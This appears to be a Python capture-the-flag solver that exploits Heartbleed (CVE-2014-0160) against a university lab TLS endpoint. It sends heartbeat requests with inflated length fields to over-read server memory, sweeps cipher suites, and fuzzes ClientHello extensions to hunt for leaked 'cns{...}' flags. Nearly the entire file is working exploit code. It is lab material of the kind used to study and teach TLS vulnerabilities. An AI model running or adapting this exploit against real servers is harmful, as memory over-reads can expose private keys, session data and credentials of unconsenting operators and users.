#!/usr/bin/env python3
"""
solve_heartbleed.py -- Heartbleed (CVE-2014-0160) client for the lab endpoint.

    # over-read sweep with the default (GCM) suite, then the CBC suites:
    python3 solve_heartbleed.py cns-test.idlab.uantwerpen.be 50021 --sni legacy.cns.local

    # just prove the handshake and negotiated cipher:
    python3 solve_heartbleed.py HOST PORT --mode handshake

    # a wider hunt (doubling to find the crash edge, then sweeps down):
    python3 solve_heartbleed.py HOST PORT --mode hunt

    # handshake-time fuzzing (extra/oversized extensions) for a hello-stage leak:
    python3 solve_heartbleed.py HOST PORT --mode fuzz --rounds 2000

It completes a real TLS 1.2 handshake (RSA key exchange, AES-GCM and AES-CBC),
then sends a Heartbeat request whose claimed payload length is larger than the
payload actually sent, and reads the over-read reply.
"""
import sys, os, argparse, re, socket
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import tlslib as T
import advcrypto as A
import heartbleed as H

FLAG = re.compile(rb"cns\{[^}]*\}")


def _report(body, verbose=True):
    flag = FLAG.search(body)
    if flag:
        print("[+] FLAG: %s" % flag.group().decode())
        return flag.group(0).decode()
    return None


def mode_handshake(a):
    c = H.TLSClient(a.host, a.port, sni=a.sni, timeout=a.timeout,
                    ciphers=bytes.fromhex(a.cipher) if a.cipher else None)
    suite = c.handshake()
    print("[*] negotiated suite: 0x%04x (%s), mode=%s" % (suite, T.cipher_name(suite), c.mode))
    c.close()
    return 0


def mode_sweep(a):
    ciphers = [a.cipher] if a.cipher else ["009c", "002f", "003c", "0035"]
    found = None
    for cs in ciphers:
        print("[*] suite 0x%s (%s)" % (cs, T.cipher_name(int(cs, 16))))
        for claimed in range(a.hi, a.lo - 1, -1):
            pt = H.leak_once(a.host, a.port, claimed, sni=a.sni, ciphers=bytes.fromhex(cs),
                             read_timeout=a.timeout)
            if pt is None:
                continue
            body = pt[3:]
            if a.verbose and (claimed == a.hi or claimed % 8 == 0):
                print("   claimed=%#x -> %d bytes  %s" % (claimed, len(body),
                      A.hx(body[:32]).replace("\n", " ")))
            if _report(body):
                found = True
                break
        if found:
            break
    if not found:
        print("[-] no cns{...} in the reachable heartbeat window on these suites")
    return 0 if found else 1


def mode_hunt(a):
    r = H.hunt(a.host, a.port, sni=a.sni, verbose=a.verbose)
    if r["flag"]:
        print("[+] FLAG: %s" % r["flag"])
        return 0
    print("[-] hunt found no flag; longest leak:")
    print(A.hx(H.best_leak(r["leaks"])[:256]))
    return 1


def mode_fuzz(a):
    """Handshake-stage fuzzing: oversized/lying extension lengths can make a buggy
    hello parser echo extra memory before ServerHelloDone."""
    import os as _os
    rng = _os.urandom
    for i in range(a.rounds):
        try:
            s = socket.create_connection((a.host, a.port), timeout=a.timeout)
            s.settimeout(3)
            cr = rng(32)
            kind = i % 5
            ch = T.build_client_hello(cr, server_name=a.sni or "x")
            if kind == 1:      # corrupt the heartbeat extension length
                ch = ch.replace(b"\x00\x0f\x00\x01\x01", b"\x00\x0f" + rng(2))
            elif kind == 2:    # add a random trailing extension blob
                ch = ch + rng(int.from_bytes(rng(1), "big"))
            elif kind == 3:    # huge session id
                ch = ch[:43] + bytes([255]) + rng(255) + ch[44:]
            elif kind == 4:    # random extra extension
                ch = ch + b"\x00\xff" + rng(2) + rng(8)
            s.sendall(bytes([22]) + b"\x03\x01" +
                      len(ch).to_bytes(2, "big") + ch)
            data = b""
            while True:
                hdr = s.recv(5)
                if len(hdr) < 5:
                    break
                n = int.from_bytes(hdr[3:5], "big")
                d = b""
                while len(d) < n:
                    c = s.recv(n - len(d))
                    if not c:
                        break
                    d += c
                data += d
                if b"\x0e\x00\x00\x00" in data or len(data) > 20000:
                    break
            s.close()
            if _report(data):
                return 0
        except Exception:
            continue
    print("[-] fuzz found no leak after %d rounds" % a.rounds)
    return 1


def main():
    ap = argparse.ArgumentParser(description="Heartbleed client")
    ap.add_argument("host", nargs="?", default="cns-test.idlab.uantwerpen.be")
    ap.add_argument("port", nargs="?", type=int, default=50021)
    ap.add_argument("--sni", default="legacy.cns.local")
    ap.add_argument("--cipher", help="force one cipher suite, e.g. 002f")
    ap.add_argument("--mode", choices=["sweep", "hunt", "handshake", "fuzz"],
                    default="sweep")
    ap.add_argument("--lo", type=lambda x: int(x, 0), default=1)
    ap.add_argument("--hi", type=lambda x: int(x, 0), default=0x54)
    ap.add_argument("--rounds", type=int, default=1000)
    ap.add_argument("--timeout", type=float, default=4)
    ap.add_argument("--verbose", action="store_true")
    args = ap.parse_args()
    return {"handshake": mode_handshake, "sweep": mode_sweep,
            "hunt": mode_hunt, "fuzz": mode_fuzz}[args.mode](args)


if __name__ == "__main__":
    sys.exit(main())
